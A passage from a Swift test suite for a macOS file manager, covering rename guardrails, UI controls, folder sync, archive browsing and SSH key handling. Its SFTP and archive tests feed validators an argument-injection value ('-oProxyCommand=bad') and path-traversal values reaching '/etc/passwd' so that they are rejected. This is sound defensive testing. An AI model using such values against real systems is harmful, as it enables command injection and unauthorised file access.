    func mainWindowControllerInlineRenameGuardrails() async throws {
        _ = NSApplication.shared
        let origConfirmHook = WindowSheetCoordinator.confirmHandlerForTesting
        defer { WindowSheetCoordinator.confirmHandlerForTesting = origConfirmHook }

        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let notesURL = dir.appendingPathComponent("notes.txt")
        try Data("hello".utf8).write(to: notesURL)
        let subDir = dir.appendingPathComponent("Sub", isDirectory: true)
        try FileManager.default.createDirectory(at: subDir, withIntermediateDirectories: true)
        let nestedURL = subDir.appendingPathComponent("nested.txt")
        try Data("nested".utf8).write(to: nestedURL)

        let settingsURL = dir.appendingPathComponent("settings.json")
        let state = AppState(settingsURL: settingsURL, monitorVolumes: false)
        let controller = MainWindowController(state: state)
        controller.previewPanel.disableLiveQuickLookView = true
        defer {
            controller.terminalPanel.terminateSession()
            controller.window?.orderOut(nil)
        }

        let paneID = try #require(state.activePane?.id)
        let browser = try #require(controller.workspaceGrid.paneView(for: paneID)?.browserView)
        browser.showMode(.list, pushEntries: false)
        let notesEntry = FileService.makeEntry(for: notesURL)
        browser.listView.setEntries([notesEntry], sortKey: .name, ascending: true)
        browser.listView.layoutSubtreeIfNeeded()

        // 1. Colon in name is rejected before any confirmation sheet and leaves file untouched.
        var promptCalls: [(title: String, confirmTitle: String, cancelTitle: String)] = []
        WindowSheetCoordinator.confirmHandlerForTesting = { title, _, confirmTitle, cancelTitle, _, _ in
            promptCalls.append((title: title, confirmTitle: confirmTitle, cancelTitle: cancelTitle))
            return true
        }
        await controller.commitInlineRenameForTesting(entry: notesEntry, to: "notes:bad.txt", paneID: paneID)
        #expect(promptCalls.isEmpty)
        #expect(FileManager.default.fileExists(atPath: notesURL.path))
        #expect(state.statusMessage == FileService.invalidItemNameMessage(for: "notes:bad.txt"))
        #expect(!state.undoService.canUndo)

        // 2. Cancelling extension change aborts rename, records no undo, and reverts the inline list label.
        if let cell = browser.listView.nameCellViewForTesting(at: 0) {
            cell.nameField.stringValue = "notes.md"
        }
        WindowSheetCoordinator.confirmHandlerForTesting = { title, _, confirmTitle, cancelTitle, _, _ in
            promptCalls.append((title: title, confirmTitle: confirmTitle, cancelTitle: cancelTitle))
            return false
        }
        await controller.commitInlineRenameForTesting(entry: notesEntry, to: "notes.md", paneID: paneID)
        #expect(promptCalls.count == 1)
        #expect(promptCalls[0].confirmTitle.contains(".md"))
        #expect(promptCalls[0].cancelTitle.contains(".txt"))
        #expect(FileManager.default.fileExists(atPath: notesURL.path))
        #expect(!FileManager.default.fileExists(atPath: dir.appendingPathComponent("notes.md").path))
        #expect(!state.undoService.canUndo)
        if let cell = browser.listView.nameCellViewForTesting(at: 0) {
            #expect(cell.nameField.stringValue == "notes.txt")
        }

        // 3. Confirming extension change renames the file and records undo.
        promptCalls.removeAll()
        WindowSheetCoordinator.confirmHandlerForTesting = { title, _, confirmTitle, cancelTitle, _, _ in
            promptCalls.append((title: title, confirmTitle: confirmTitle, cancelTitle: cancelTitle))
            return true
        }
        await controller.commitInlineRenameForTesting(entry: notesEntry, to: "notes.md", paneID: paneID)
        let mdURL = dir.appendingPathComponent("notes.md")
        #expect(promptCalls.count == 1)
        #expect(FileManager.default.fileExists(atPath: mdURL.path))
        #expect(!FileManager.default.fileExists(atPath: notesURL.path))
        #expect(state.undoService.canUndo)

        // 4. Combined leading-dot + extension change aborts immediately on first cancel without showing second prompt.
        let mdEntry = FileService.makeEntry(for: mdURL)
        promptCalls.removeAll()
        WindowSheetCoordinator.confirmHandlerForTesting = { title, _, confirmTitle, cancelTitle, _, _ in
            promptCalls.append((title: title, confirmTitle: confirmTitle, cancelTitle: cancelTitle))
            return false
        }
        await controller.commitInlineRenameForTesting(entry: mdEntry, to: ".notes.txt", paneID: paneID)
        #expect(promptCalls.count == 1)
        #expect(FileManager.default.fileExists(atPath: mdURL.path))
        #expect(!FileManager.default.fileExists(atPath: dir.appendingPathComponent(".notes.txt").path))

        // 5. Confirming both leading-dot and extension prompts in fixed order commits the rename.
        promptCalls.removeAll()
        WindowSheetCoordinator.confirmHandlerForTesting = { title, _, confirmTitle, cancelTitle, _, _ in
            promptCalls.append((title: title, confirmTitle: confirmTitle, cancelTitle: cancelTitle))
            return true
        }
        await controller.commitInlineRenameForTesting(entry: mdEntry, to: ".notes.txt", paneID: paneID)
        #expect(promptCalls.count == 2)
        #expect(promptCalls[1].confirmTitle.contains(".txt"))
        #expect(promptCalls[1].cancelTitle.contains(".md"))
        #expect(FileManager.default.fileExists(atPath: dir.appendingPathComponent(".notes.txt").path))

        // 6. Nested column inline rename uses the same guardrail and respects cancel vs confirm.
        let nestedEntry = FileService.makeEntry(for: nestedURL)
        promptCalls.removeAll()
        WindowSheetCoordinator.confirmHandlerForTesting = { title, _, confirmTitle, cancelTitle, _, _ in
            promptCalls.append((title: title, confirmTitle: confirmTitle, cancelTitle: cancelTitle))
            return false
        }
        await controller.commitInlineRenameInColumnForTesting(entry: nestedEntry, to: "nested.log", paneID: paneID, depth: 1)
        #expect(promptCalls.count == 1)
        #expect(FileManager.default.fileExists(atPath: nestedURL.path))
        #expect(!FileManager.default.fileExists(atPath: subDir.appendingPathComponent("nested.log").path))

        promptCalls.removeAll()
        WindowSheetCoordinator.confirmHandlerForTesting = { title, _, confirmTitle, cancelTitle, _, _ in
            promptCalls.append((title: title, confirmTitle: confirmTitle, cancelTitle: cancelTitle))
            return true
        }
        await controller.commitInlineRenameInColumnForTesting(entry: nestedEntry, to: "nested.log", paneID: paneID, depth: 1)
        #expect(promptCalls.count == 1)
        #expect(FileManager.default.fileExists(atPath: subDir.appendingPathComponent("nested.log").path))
    }

    @MainActor
    @Test("InlineRenameOverlayField selects UTF-16 stem cleanly for emoji, CJK, and folders")
    func inlineRenameStemSelection() {
        let emojiFile = InlineRenameOverlayField.stemSelectionRange(for: "🚀报告_v1.pdf", isDirectory: false)
        let expectedEmojiStem = ("🚀报告_v1" as NSString).length
        #expect(emojiFile == NSRange(location: 0, length: expectedEmojiStem))

        let folderRange = InlineRenameOverlayField.stemSelectionRange(for: "Docs.2026", isDirectory: true)
        #expect(folderRange == NSRange(location: 0, length: ("Docs.2026" as NSString).length))
    }

    @Test("ShortcutRegistry detects conflicts and UserSettings encodes customShortcuts cleanly")
    func shortcutRegistryAndSettings() throws {
        let customBinding = KeyBinding(key: "k", modifiers: [.command])
        let conflict = ShortcutRegistry.findConflict(for: customBinding, excluding: .newTab, custom: [:])
        #expect(conflict == .commandPalette)

        let safeBinding = KeyBinding(key: "j", modifiers: [.command, .option])
        let noConflict = ShortcutRegistry.findConflict(for: safeBinding, excluding: .newTab, custom: [:])
        #expect(noConflict == nil)

        var settings = UserSettings()
        settings.customShortcuts[ShortcutActionID.newTab.rawValue] = safeBinding
        let encoded = try JSONEncoder().encode(settings)
        let decoded = try JSONDecoder().decode(UserSettings.self, from: encoded)
        #expect(decoded.customShortcuts[ShortcutActionID.newTab.rawValue] == safeBinding)
        #expect(ShortcutRegistry.effectiveBinding(for: .newTab, custom: decoded.customShortcuts) == safeBinding)
    }

    @Test("NetworkService discovers SSH identities, validates permissions, rejects bad SFTP paths, and decodes legacy config")
    func sshKeyDiscoveryAndValidation() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let key1 = dir.appendingPathComponent("id_ed25519")
        let key1Pub = dir.appendingPathComponent("id_ed25519.pub")
        let key2 = dir.appendingPathComponent("work_rsa")
        let known = dir.appendingPathComponent("known_hosts")
        try Data("PRIVATE".utf8).write(to: key1)
        try Data("PUBLIC".utf8).write(to: key1Pub)
        try Data("PRIVATE2".utf8).write(to: key2)
        try Data("hosts".utf8).write(to: known)
        try FileManager.default.setAttributes([.posixPermissions: 0o600], ofItemAtPath: key1.path)
        try FileManager.default.setAttributes([.posixPermissions: 0o644], ofItemAtPath: key2.path)

        let discovered = NetworkService.discoverSSHIdentityFiles(sshDirectory: dir)
        #expect(discovered.map(\.name) == ["id_ed25519", "work_rsa"])
        #expect(discovered.first?.isPermissionsSecure == true)
        #expect(discovered.last?.isPermissionsSecure == false)

        if case .failure(let err) = NetworkService.fixSSHKeyPermissions(path: key2.path) {
            Issue.record("fixSSHKeyPermissions failed: \(err.message)")
        }
        let updated = NetworkService.discoverSSHIdentityFiles(sshDirectory: dir)
        #expect(updated.last?.isPermissionsSecure == true)

        if case .success = NetworkService.validatedSFTPPath("-oProxyCommand=bad") {
            Issue.record("Should reject leading dash in SFTP path")
        }
        if case .success = NetworkService.validatedSFTPPath("/home/../etc/passwd") {
            Issue.record("Should reject parent traversal in SFTP path")
        }

        // 旧版 ServerConnectionConfig 无 sshIdentityFile 字段仍能正常解码
        let legacyJSON = #"{"name":"NAS","kind":"SFTP","host":"nas.local","port":22,"username":"u","basePath":"/","useTLS":false}"#
        let cfg = try JSONDecoder().decode(ServerConnectionConfig.self, from: Data(legacyJSON.utf8))
        #expect(cfg.sshIdentityFile == nil)
    }

    @MainActor
    @Test("FileColumnsView reloadColumn preserves ancestor columns after depth > 0 rename")
    func columnsReloadDepthGreaterThanZero() async throws {
        let dir = try makeTempDir()
        let sub = dir.appendingPathComponent("Parent")
        let childA = sub.appendingPathComponent("before.txt")
        let childB = sub.appendingPathComponent("before_renamed.txt")
        defer { try? FileManager.default.removeItem(at: dir) }
        try FileManager.default.createDirectory(at: sub, withIntermediateDirectories: true)
        try Data("hi".utf8).write(to: childA)

        let colView = FileColumnsView(frame: NSRect(x: 0, y: 0, width: 620, height: 320))
        colView.setEntries(FileService.loadEntries(at: dir))
        colView.selectURLs([sub])
        await colView.waitForPendingColumnLoads()
        #expect(colView.columnSelectionCounts == [1, 0])

        try FileManager.default.moveItem(at: childA, to: childB)
        colView.reloadColumn(at: 1, directory: sub, selecting: childB)
        await colView.waitForPendingColumnLoads()
        #expect(colView.columnSelectionCounts == [1, 1])
        #expect(colView.selectedEntries.first?.name == "before_renamed.txt")
    }

    @MainActor
    private final class BinaryToggleActionTarget: NSObject {
        var senders: [AnyObject] = []

        @objc func handleToggle(_ sender: AnyObject) {
            senders.append(sender)
        }
    }

    @MainActor
    @Test("Gotoo UI primitives support all styles, dynamic titles, cards, and theme updates cleanly")
    func gotooUIPrimitivesAndSecondaryWindows() throws {
        // Ensure AppKit is initialized in headless test runner
        _ = NSApplication.shared

        for style in [GotooPillButton.Style.neutral, .accent, .ghost, .destructive] {
            let btn = GotooPillButton(title: "动作", symbol: "sparkles", style: style)
            btn.frame = NSRect(origin: .zero, size: btn.intrinsicContentSize)
            #expect(btn.bezelStyle == .flexiblePush)
            #expect(btn.intrinsicContentSize.width > 20)
            #expect(btn.intrinsicContentSize.height >= 24)
            btn.isEnabled = false
            btn.displayIfNeeded()
            btn.isEnabled = true
            btn.applyTheme()
        }

        let seg = GotooSegmentedPill(titles: ["标签一", "标签二"])
        var picked = -1
        seg.onSelect = { picked = $0 }
        let initialWidth = seg.intrinsicContentSize.width
        #expect(initialWidth > 100)
        #expect(seg.intrinsicContentSize.height == 26)
        seg.setTitle("待审收件箱 (12)", at: 0)
        #expect(seg.intrinsicContentSize.width >= initialWidth)
        seg.selectedIndex = 1
        seg.applyTheme()
        #expect(picked == -1)

        let card = GotooCardView(frame: NSRect(x: 0, y: 0, width: 300, height: 180))
        card.layoutSubtreeIfNeeded()
        card.applyTheme()
        #expect(card.contentContainer.bounds.size == NSSize(width: 300, height: 180))

        let searchField = GotooCapsuleSearchField(frame: NSRect(x: 0, y: 0, width: 220, height: 26))
        searchField.stringValue = "test"
        searchField.layoutSubtreeIfNeeded()
        searchField.applyTheme()
        #expect(searchField.stringValue == "test")

        let spaceEvent = try #require(
            NSEvent.keyEvent(
                with: .keyDown,
                location: .zero,
                modifierFlags: [],
                timestamp: 0,
                windowNumber: 0,
                context: nil,
                characters: " ",
                charactersIgnoringModifiers: " ",
                isARepeat: false,
                keyCode: 49
            ))
        let toggleActionTarget = BinaryToggleActionTarget()

        var toggleCallbacks: [Bool] = []
        let toggle = GotooToggleSwitch(isOn: false) { toggleCallbacks.append($0) }
        toggle.target = toggleActionTarget
        toggle.action = #selector(BinaryToggleActionTarget.handleToggle(_:))
        toggle.layoutSubtreeIfNeeded()
        toggle.isOn = true
        toggle.applyTheme()
        #expect(toggle.intrinsicContentSize == NSSize(width: 36, height: 24))
        #expect(toggle.isOn)
        #expect(toggleCallbacks.isEmpty)
        #expect(toggleActionTarget.senders.isEmpty)

        #expect(toggle.accessibilityPerformPress())
        #expect(!toggle.isOn)
        #expect(toggleCallbacks == [false])
        #expect(toggleActionTarget.senders.count == 1)
        #expect(toggleActionTarget.senders.last === toggle)

        toggle.keyDown(with: spaceEvent)
        #expect(toggle.isOn)
        #expect(toggleCallbacks == [false, true])
        #expect(toggleActionTarget.senders.count == 2)
        #expect(toggleActionTarget.senders.last === toggle)

        toggle.isEnabled = false
        #expect(!toggle.accessibilityPerformPress())
        toggle.keyDown(with: spaceEvent)
        #expect(toggle.isOn)
        #expect(toggleCallbacks == [false, true])
        #expect(toggleActionTarget.senders.count == 2)
        toggle.isEnabled = true

        let textField = GotooCapsuleTextField(secure: false, frame: NSRect(x: 0, y: 0, width: 240, height: 28))
        textField.stringValue = "http://localhost:11434/v1"
        textField.layoutSubtreeIfNeeded()
        textField.applyTheme()
        #expect(textField.stringValue == "http://localhost:11434/v1")

        let pop = GotooPopUpButton(frame: NSRect(x: 0, y: 0, width: 200, height: 26))
        pop.setItems(["选项 A", "选项 B", "选项 C"], selectedIndex: 1)
        pop.layoutSubtreeIfNeeded()
        pop.applyTheme()
        #expect(pop.titleOfSelectedItem == "选项 B")
        pop.selectItem(withTitle: "选项 C")
        #expect(pop.indexOfSelectedItem == 2)

        let checkboxActionTarget = BinaryToggleActionTarget()
        var checkboxCallbacks: [Bool] = []
        let checkbox = GotooCheckBox(title: "包含子目录", isChecked: true) { checkboxCallbacks.append($0) }
        checkbox.target = checkboxActionTarget
        checkbox.action = #selector(BinaryToggleActionTarget.handleToggle(_:))
        #expect(checkbox.isChecked)
        #expect(checkbox.intrinsicContentSize.width > 60)
        checkbox.isChecked = false
        checkbox.applyTheme()
        #expect(!checkbox.isChecked)
        #expect(checkboxCallbacks.isEmpty)
        #expect(checkboxActionTarget.senders.isEmpty)

        #expect(checkbox.accessibilityPerformPress())
        #expect(checkbox.isChecked)
        #expect(checkboxCallbacks == [true])
        #expect(checkboxActionTarget.senders.count == 1)
        #expect(checkboxActionTarget.senders.last === checkbox)

        checkbox.keyDown(with: spaceEvent)
        #expect(!checkbox.isChecked)
        #expect(checkboxCallbacks == [true, false])
        #expect(checkboxActionTarget.senders.count == 2)
        #expect(checkboxActionTarget.senders.last === checkbox)

        checkbox.isEnabled = false
        #expect(!checkbox.accessibilityPerformPress())
        checkbox.keyDown(with: spaceEvent)
        #expect(!checkbox.isChecked)
        #expect(checkboxCallbacks == [true, false])
        #expect(checkboxActionTarget.senders.count == 2)
        checkbox.isEnabled = true

        let statusBadge = GotooStatusBadge(frame: NSRect(x: 0, y: 0, width: 90, height: 20))
        statusBadge.configure(text: "✓ 匹配 SHA-256", tint: .systemGreen)
        #expect(!statusBadge.isHidden)
        statusBadge.configure(text: "", tint: .secondaryLabelColor)
        #expect(statusBadge.isHidden)

        let hdrCell = GotooTableHeaderCell(textCell: "名称")
        #expect(hdrCell.stringValue == "名称")

        let readOnlyCapsule = GotooCapsuleTextField(frame: NSRect(x: 0, y: 0, width: 220, height: 26))
        readOnlyCapsule.isEditable = false
        readOnlyCapsule.stringValue = "deadbeef"
        #expect(!readOnlyCapsule.isEditable)
        #expect(readOnlyCapsule.stringValue == "deadbeef")

        let keyBadge = ShortcutBadgeView()
        keyBadge.text = "⌘K"
        keyBadge.isHighlighted = true
        #expect(!keyBadge.isHidden)
        #expect(keyBadge.isHighlighted)
    }

    @MainActor
    @Test("CommandPaletteView aligns table column within scroll content width and secondary windows avoid legacy Aqua controls")
    func commandPaletteAndThemedWindowAudit() throws {
        _ = NSApplication.shared

        func containsLegacyControl(in root: NSView?) -> Bool {
            guard let root else { return false }
            if root is NSSegmentedControl || root is NSSearchField || root is NSPopUpButton {
                return true
            }
            if let btn = root as? NSButton,
                !(btn is GotooPillButton),
                btn.bezelStyle == .push || btn.bezelStyle == .accessoryBar
            {
                return true
            }
            return root.subviews.contains(where: { containsLegacyControl(in: $0) })
        }

        func countSecureFields(in root: NSView?) -> Int {
            guard let root else { return 0 }
            let selfCount = (root is NSSecureTextField) ? 1 : 0
            return selfCount + root.subviews.reduce(0) { $0 + countSecureFields(in: $1) }
        }

        let palette = CommandPaletteView()
        palette.open(relativeTo: nil, activeEntries: [])
        palette.orderOut(nil)
        if let scroll = palette.contentView?.subviews.first?.subviews.compactMap({ $0 as? NSScrollView }).first,
            let table = scroll.documentView as? NSTableView,
            let col = table.tableColumns.first
        {
            #expect(col.width <= scroll.contentSize.width + 0.5)
        }

        let cloudWin = CloudDriveWindowController()
        #expect(cloudWin.window?.titlebarAppearsTransparent == true)
        #expect(!containsLegacyControl(in: cloudWin.window?.contentView))
        cloudWin.applyTheme()

        let original = AppState.shared.settings
        defer {
            AppState.shared.replaceSettings(original)
            SettingsStore.save(original)
        }

        let prefsWin = PreferencesWindowController()
        #expect(prefsWin.window?.titlebarAppearsTransparent == true)
        #expect(prefsWin.window?.styleMask.contains(.fullSizeContentView) == true)
        for page in PreferencesPageID.allCases {
            prefsWin.showPage(page)
            #expect(!containsLegacyControl(in: prefsWin.window?.contentView))
        }

        // Strict local hides BYOK API key field; per-path .allowCloud or hybridOptIn reveals it
        AppState.shared.updateSettings {
            $0.ai.privacyMode = .strictLocal
            $0.ai.pathPermissionRules = []
        }
        prefsWin.showPage(.ai)
        #expect(countSecureFields(in: prefsWin.window?.contentView) == 0)

        AppState.shared.updateSettings {
            $0.ai.privacyMode = .strictLocal
            $0.ai.setPathPermission(.allowCloud, forPath: "/tmp/gotoo-cloud-allowed-test")
        }
        prefsWin.showPage(.ai)
        #expect(countSecureFields(in: prefsWin.window?.contentView) == 1)

        AppState.shared.updateSettings {
            $0.ai.pathPermissionRules = []
            $0.ai.privacyMode = .hybridOptIn
        }
        prefsWin.showPage(.ai)
        #expect(countSecureFields(in: prefsWin.window?.contentView) == 1)

        AppState.shared.applyTheme(preset: .nordic, appearance: .dark)
        prefsWin.applyTheme()
        prefsWin.showPage(.themes)
        #expect(!containsLegacyControl(in: prefsWin.window?.contentView))

        let plan = AIActionPlan(
            origin: .intentOmnibar,
            title: "测试方案",
            summary: "测试摘要",
            providerName: "Test",
            operations: []
        )
        let diffWin = GhostDiffWindowController(plan: plan)
        #expect(!containsLegacyControl(in: diffWin.window?.contentView))

        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let dedupeWin = DedupeStudioWindowController(directory: dir, precomputedGroups: [], embedded: true)
        #expect(!containsLegacyControl(in: dedupeWin.rootView))
        #expect(!containsLegacyControl(in: dedupeWin.embeddedHeaderAccessoryView))

        let db = try SQLiteDatabase(url: dir.appendingPathComponent("ai.sqlite"))
        let inboxEngine = AutoInboxEngine(database: db)
        let inboxWin = AutoInboxRulesWindowController(engine: inboxEngine, embedded: true)
        #expect(!containsLegacyControl(in: inboxWin.rootView))
        #expect(!containsLegacyControl(in: inboxWin.embeddedHeaderAccessoryView))

        let journal = TransactionJournal(database: db)
        let timelineWin = TransactionTimelineWindowController(journal: journal, embedded: true)
        #expect(!containsLegacyControl(in: timelineWin.rootView))
        #expect(!containsLegacyControl(in: timelineWin.embeddedHeaderAccessoryView))

        let syncLeft = dir.appendingPathComponent("SyncL", isDirectory: true)
        let syncRight = dir.appendingPathComponent("SyncR", isDirectory: true)
        try FileManager.default.createDirectory(at: syncLeft, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: syncRight, withIntermediateDirectories: true)
        let syncWin = FolderSyncWindowController(leftURL: syncLeft, rightURL: syncRight)
        #expect(syncWin.window?.titlebarAppearsTransparent == true)
        #expect(!containsLegacyControl(in: syncWin.window?.contentView))

        let zipSrc = dir.appendingPathComponent("zip_audit.txt")
        let zipOut = dir.appendingPathComponent("audit.zip")
        try Data("audit".utf8).write(to: zipSrc)
        let zipEntry = FileService.makeEntry(for: zipSrc)
        _ = FileService.compress([zipEntry], to: zipOut, format: .zip)
        let arcWin = ArchiveInspectorWindowController(archiveURL: zipOut)
        #expect(arcWin.window?.titlebarAppearsTransparent == true)
        #expect(!containsLegacyControl(in: arcWin.window?.contentView))

        let renameWin = BatchRenameWindowController(entries: [zipEntry])
        #expect(renameWin.window?.titlebarAppearsTransparent == true)
        #expect(!containsLegacyControl(in: renameWin.window?.contentView))

        let infoWin = FileInfoWindowController(entry: zipEntry)
        #expect(infoWin.window?.titlebarAppearsTransparent == true)
        #expect(!containsLegacyControl(in: infoWin.window?.contentView))

        let convertWin = ConvertImageWindowController(entries: [])
        #expect(convertWin.window?.titlebarAppearsTransparent == true)
        #expect(!containsLegacyControl(in: convertWin.window?.contentView))

        let hashWin = FileHashWindowController(url: zipSrc)
        #expect(hashWin.window?.titlebarAppearsTransparent == true)
        #expect(!containsLegacyControl(in: hashWin.window?.contentView))

        let matchWin = MatchSelectWindowController()
        #expect(matchWin.window?.titlebarAppearsTransparent == true)
        #expect(!containsLegacyControl(in: matchWin.window?.contentView))

        let syncSelectWin = SyncSelectWindowController()
        #expect(syncSelectWin.window?.titlebarAppearsTransparent == true)
        #expect(!containsLegacyControl(in: syncSelectWin.window?.contentView))

        let compressWin = CompressOptionsWindowController(defaultName: "Audit")
        #expect(compressWin.window?.titlebarAppearsTransparent == true)
        #expect(!containsLegacyControl(in: compressWin.window?.contentView))

        let connectWin = ConnectServerWindowController()
        #expect(connectWin.window?.titlebarAppearsTransparent == true)
        #expect(!containsLegacyControl(in: connectWin.window?.contentView))
    }

    @Test("FolderSyncService scans one-way and two-way diffs, respects exclusions, and records journal")
    func folderSyncScanAndExecute() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let left = dir.appendingPathComponent("Left", isDirectory: true)
        let right = dir.appendingPathComponent("Right", isDirectory: true)
        try FileManager.default.createDirectory(at: left.appendingPathComponent("sub"), withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: right.appendingPathComponent("sub"), withIntermediateDirectories: true)

        try Data("left-only".utf8).write(to: left.appendingPathComponent("a.txt"))
        try Data("ignored".utf8).write(to: left.appendingPathComponent("cache.tmp"))
        try Data("right-only".utf8).write(to: right.appendingPathComponent("sub/b.txt"))

        let sharedL = left.appendingPathComponent("shared.txt")
        let sharedR = right.appendingPathComponent("shared.txt")
        try Data("older".utf8).write(to: sharedL)
        try Data("newer-content".utf8).write(to: sharedR)
        let oldDate = Date(timeIntervalSinceNow: -3600)
        try FileManager.default.setAttributes([.modificationDate: oldDate], ofItemAtPath: sharedL.path)

        let oneWayRight = FolderSyncService.scan(
            leftRoot: left,
            rightRoot: right,
            options: FolderSyncOptions(mode: .updateRight, includeHidden: false, deleteExtraneous: false, excludePatterns: ["*.tmp"])
        )
        #expect(!oneWayRight.contains(where: { $0.relativePath == "cache.tmp" }))
        #expect(oneWayRight.first(where: { $0.relativePath == "a.txt" })?.action == .copyToRight)
        #expect(oneWayRight.first(where: { $0.relativePath == "sub/b.txt" })?.action == .skip)

        let twoWay = FolderSyncService.scan(
            leftRoot: left,
            rightRoot: right,
            options: FolderSyncOptions(mode: .twoWay, includeHidden: false, deleteExtraneous: false, excludePatterns: ["*.tmp"])
        )
        #expect(twoWay.first(where: { $0.relativePath == "a.txt" })?.action == .copyToRight)
        #expect(twoWay.first(where: { $0.relativePath == "sub/b.txt" })?.action == .copyToLeft)
        #expect(twoWay.first(where: { $0.relativePath == "shared.txt" })?.action == .copyToLeft)

        let db = try SQLiteDatabase(url: dir.appendingPathComponent("sync.sqlite"))
        let journal = TransactionJournal(database: db)
        let res = FolderSyncService.execute(items: twoWay, leftRoot: left, rightRoot: right, journal: journal)
        #expect(res.succeeded == 3)
        #expect(res.failed == 0)
        #expect(res.transactionID != nil)
        #expect(FileManager.default.fileExists(atPath: right.appendingPathComponent("a.txt").path))
        #expect(FileManager.default.fileExists(atPath: left.appendingPathComponent("sub/b.txt").path))
        let syncedLeftShared = try String(contentsOf: sharedL, encoding: .utf8)
        #expect(syncedLeftShared == "newer-content")
    }

    @Test("ArchiveBrowseService lists ZIP and TAR.GZ hierarchies, previews content, extracts selectively, and blocks Zip-Slip")
    func archiveBrowseServiceEndToEnd() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        #expect(ArchiveBrowseService.sanitizeRelativePath("../etc/passwd") == nil)
        #expect(ArchiveBrowseService.sanitizeRelativePath("/abs/path") == "abs/path")
        #expect(ArchiveBrowseService.sanitizeRelativePath("./nested/../escape") == nil)
        #expect(ArchiveBrowseService.sanitizeRelativePath("./docs/readme.md") == "docs/readme.md")

        let src = dir.appendingPathComponent("Src", isDirectory: true)
        let nested = src.appendingPathComponent("nested", isDirectory: true)
        try FileManager.default.createDirectory(at: nested, withIntermediateDirectories: true)
        let topFile = src.appendingPathComponent("top.txt")
        let innerFile = nested.appendingPathComponent("inner.md")
        try Data("top-payload".utf8).write(to: topFile)
        try Data("# Inner Heading".utf8).write(to: innerFile)

        let zipURL = dir.appendingPathComponent("bundle.zip")
        let tarURL = dir.appendingPathComponent("bundle.tar.gz")
        let entries = [FileService.makeEntry(for: topFile), FileService.makeEntry(for: nested)]
        #expect((try? FileService.compress(entries, to: zipURL, format: .zip).get()) != nil)
        #expect((try? FileService.compress(entries, to: tarURL, format: .tarGz).get()) != nil)

        for archiveURL in [zipURL, tarURL] {
            let listed = try ArchiveBrowseService.listEntries(in: archiveURL).get()
            let rootChildren = ArchiveBrowseService.children(of: "", in: listed)
            #expect(rootChildren.contains(where: { $0.name == "nested" && $0.isDirectory }))
            #expect(rootChildren.contains(where: { $0.name == "top.txt" && !$0.isDirectory }))

            let nestedChildren = ArchiveBrowseService.children(of: "nested", in: listed)
            #expect(nestedChildren.count == 1)
            #expect(nestedChildren.first?.name == "inner.md")

            let preview = ArchiveBrowseService.previewData(for: "nested/inner.md", in: archiveURL)
            #expect(preview.flatMap { String(data: $0, encoding: .utf8) } == "# Inner Heading")

            let extractDest = dir.appendingPathComponent("Extract-\(archiveURL.lastPathComponent)", isDirectory: true)
            let count = try ArchiveBrowseService.extractSelected(["nested/inner.md"], from: archiveURL, to: extractDest).get()
            #expect(count == 1)
            #expect(FileManager.default.fileExists(atPath: extractDest.appendingPathComponent("nested/inner.md").path))
            #expect(!FileManager.default.fileExists(atPath: extractDest.appendingPathComponent("top.txt").path))
        }
    }

    @Test("NewFileTemplate, QuickLaunchService, PathBar completion, FileColoringService, and UserSettings compatibility")
    @MainActor
    func newFeaturesCoreAndSettingsRoundTrip() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        var comps = DateComponents()
        comps.year = 2026
        comps.month = 12
        comps.day = 5
        comps.hour = 9
        comps.minute = 30
        let fixedDate = Calendar(identifier: .gregorian).date(from: comps)!

        let expanded = FileService.expandTemplateVariables("note_$date(yyyy-MM-dd)_$year.md", now: fixedDate)
        #expect(expanded == "note_2026-12-05_2026.md")

        let shTpl = NewFileTemplate(
            name: "Shell",
            fileNamePattern: "run_$date(yyyyMMdd).sh",
            defaultContent: "#!/bin/zsh\necho $year\n",
            makeExecutable: true
        )
        let createdURL = try FileService.createFileFromTemplate(shTpl, in: dir, now: fixedDate).get()
        #expect(createdURL.lastPathComponent == "run_20261205.sh")
        let scriptContent = try String(contentsOf: createdURL, encoding: .utf8)
        #expect(scriptContent.contains("2026"))
        let perms = (try FileManager.default.attributesOfItem(atPath: createdURL.path)[.posixPermissions] as? NSNumber)?.intValue ?? 0
        #expect((perms & 0o111) != 0)

        let subAlpha = dir.appendingPathComponent("AlphaProjects", isDirectory: true)
        try FileManager.default.createDirectory(at: subAlpha, withIntermediateDirectories: true)
        let pathBar = PathBarView(frame: .zero)
        let completed = pathBar.completePathPrefix(dir.appendingPathComponent("Alp").path)
        #expect(completed == subAlpha.path + "/")

        let entryA = FileService.makeEntry(for: createdURL)
        let expandedCmd = QuickLaunchService.expandVariables(
            "cat $file --dir $folder --stash $stash_items",
            folder: dir,
            selection: [entryA],
            stash: [entryA],
            shellEscape: true
        )
        #expect(expandedCmd.contains(createdURL.lastPathComponent))
        #expect(!QuickLaunchService.detectInstalledEditors().isEmpty)

        let extRule = FileColorRule(
            name: "Scripts",
            target: .filesOnly,
            extensions: ["sh"],
            namePattern: "^run_",
            nameMatchMode: .regex,
            maxModifiedAgeHours: 48,
            textColorHex: "#2563EB",
            backgroundColorHex: "#3B82F6"
        )
        #expect(FileColoringService.matches(entry: entryA, rule: extRule))
        let colorsOff = FileColoringService.resolveColors(for: entryA, rules: [extRule], enabled: false)
        #expect(colorsOff.textColor == nil)
        let colorsOn = FileColoringService.resolveColors(for: entryA, rules: [extRule], enabled: true)
        #expect(colorsOn.textColor != nil && colorsOn.backgroundColor != nil)

        // Legacy JSON still decodes with defaults + new fields round-trip
        let legacyJSON = #"{"themePreset":"北境蓝灰"}"#
        let decoder = JSONDecoder()
        let decodedLegacy = try decoder.decode(UserSettings.self, from: Data(legacyJSON.utf8))
        #expect(decodedLegacy.newFileTemplates.count == NewFileTemplate.builtInDefaults.count)
        #expect(decodedLegacy.fileColorRules.count == FileColoringService.defaultPresetRules.count)
        #expect(decodedLegacy.fileColoringEnabled == false)

        var custom = UserSettings()
        custom.fileColoringEnabled = true
        custom.customEditorApp = "/System/Applications/TextEdit.app"
        custom.quickLaunchItems = [QuickLaunchItem(name: "PWD", kind: .shellCommand, target: "pwd")]
